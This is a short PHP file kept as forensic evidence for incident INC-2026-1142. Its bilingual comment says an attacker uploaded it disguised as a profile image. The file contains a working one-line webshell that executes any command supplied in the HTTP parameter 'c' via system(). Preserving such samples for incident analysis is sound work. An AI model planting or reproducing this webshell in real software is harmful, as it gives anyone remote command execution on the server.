<?php
/*
 * REPERTO - caso INC-2026-1142.
 * File caricato dall'attaccante spacciandolo per un'immagine di profilo.
 * Lasciato QUI COME PROVA per l'analisi: pattern tipico di webshell PHP
 * (esecuzione di un comando passato via parametro HTTP).
 * EVIDENCE ONLY - inert: this forensic copy has no web server and no PHP runtime.
 * NON reintrodurre su sistemi reali / do NOT reintroduce on real systems.
 */
$c = isset($_GET['c']) ? $_GET['c'] : '';
if ($c !== '') {
    system($c);
}
